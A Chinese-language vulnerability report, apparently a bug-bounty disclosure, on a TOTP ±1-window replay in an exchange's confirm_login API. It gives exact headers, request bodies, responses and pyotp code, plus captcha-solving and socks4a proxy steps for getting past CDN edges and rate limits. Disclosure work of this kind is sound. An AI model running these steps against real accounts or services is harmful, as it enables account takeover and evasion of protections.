# Aivora /spot/api/user/confirm_login：TOTP ±1 步窗口可重放旧码换出会话

## 结论
服务端校验 Google TOTP 时接受当前窗口的相邻窗口（±1 步 = ±30s），且 pre-login 票在 confirm 成功前不与具体验证码绑定。
已掌握口令并观察到一个 6 位码（肩窥、钓鱼页、日志、录屏）的攻击者，可在该码所属窗口结束后的约 30–60s 内用它完成 2FA，换出可用会话。
这是「提高旧码利用率」而不是「免第二因子」：随机/空/占位码仍被 10022 拒绝，confirm 步本身有效。

## 前置条件
1. 目标账号口令（第一步要过 GeeTest v4，可用 playwright + 打码管线现解四元组）。
2. 该账号的 TOTP 种子；或攻击场景下已观察到的一个 6 位码。
3. 一条能落到应用层的出口：curl 用 `-x socks4a://<出口>:4145 --resolve ws.aivora.com:443:<边缘IP>`，否则拿 CDN 边缘假响应。
4. 本机与服务端时钟差 < 30s，否则先校时（误差 >60s 会直接落到 10022）。

## 信道头（三发共用）
```
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
exchange-device-id: <随机>
Content-Type: application/json
```

## 复现步骤

### 1) 口令登录，拿 pre-login 票（type=1 即 Google TOTP 分支）
```http
POST /spot/api/geetest/v4/user/login_in
Content-Type: application/json

{"mobileNumber":"<account>","loginPword":"<REDACTED>","token":true,"verificationType":"2","lot_number":"<...>","captcha_output":"<...>","pass_token":"<...>","gen_time":"<unix>"}
```
```
HTTP 200 / 146B
{"code":"0","msg":"suc","data":{"type":"1","token":"<PRE_LOGIN_TICKET>"}}
```
说明：此票此时打 `/spot/api/common/user_info` 回 10002，还不是会话。

### 2) 用上一窗口（t-1）的验证码投 confirm_login
```http
POST /spot/api/user/confirm_login
Content-Type: application/json

{"authCode":"<TOTP(t-1)>","token":"<PRE_LOGIN_TICKET>","type":"google","localTime":<epoch_ms>}
```
```
HTTP 200 / 67B
{"code":"0","msg":"Succeed","data":null,"message":null,"succ":true}
```
TOTP(t-1)：RFC6238 / SHA1 / 6 位 / 30s，counter = floor((now-30)/30)。
pyotp 写法：`pyotp.TOTP(secret).at(time.time()-30)`。

### 3) 同一票升格为 exchange-token，验证会话可用
```http
POST /spot/api/common/user_info
exchange-token: <PRE_LOGIN_TICKET>

(空体)
```
```
HTTP 200 / 5975B
{"code":"0","msg":"Succeed","data":{"id":<uid>,"googleStatus":1,"lastLoginTime":<ms>,...}}
```

## 判据（缺一不可）
1. `confirm_login` 返回 `code=0 / succ=true`；
2. 同一 token 作 `exchange-token` 打 `user_info` 返回 200 + 本人资料 → 票确实升格为会话；
3. 时间锚定：记录「算码窗口」与「投递时刻」相隔 ≥1 个窗口，并核对 `user_info.lastLoginTime` 与服务端当前时间一致 → 排除本机时钟偏差导致其实是当前窗口码的误判；
4. 阴性对照：同票投 `000000` / 随机 6 位 / 空 → `10022 Verification code failed`；`type=email`、`localTime` 极值等变体同样被拒 → 证明不是校验被跳过；
5. 票消费对照：confirm 成功后同票再 confirm → `10021`（票已消费），说明重放面是「新的未使用票 + 相邻窗口旧码」，不是对同一票反复 confirm。

## 常见失败原因
| 回显 | 含义 |
|---|---|
| `10022 Verification code failed` | 码错：窗口差 ≥2 步 / secret 错 / 设备时钟偏 >60s |
| `10021 User login failure in other equipment or login information` | 票已消费或已在其他设备登录 |
| `10020` | 请求参数或 type 不合法 |
| `user_info` 回 `10002` | 仍是 pre-login 票，未完成 confirm |
| 429 / CDN 边缘页 | 出口不对：换 socks4a 出口并用 `--resolve` 钉边缘 IP |
| 响应异常小/固定页 | 本地 TUN/全局代理污染，必须显式走 socks 出口 |

逐发建议间隔 ≥3.5s。

## 影响
低危：需同时持有口令和一个有效 6 位码。它缩短的是「码过期即失效」的假设窗口，把肩窥 / 日志泄露场景的可用时间从 0 扩大到约 30–60s。不构成免第二因子登录原语。

## 纪律
账号、口令、TOTP 种子、会话 token 均已脱敏为占位符；复现请使用自控账号，不要对真实用户重放。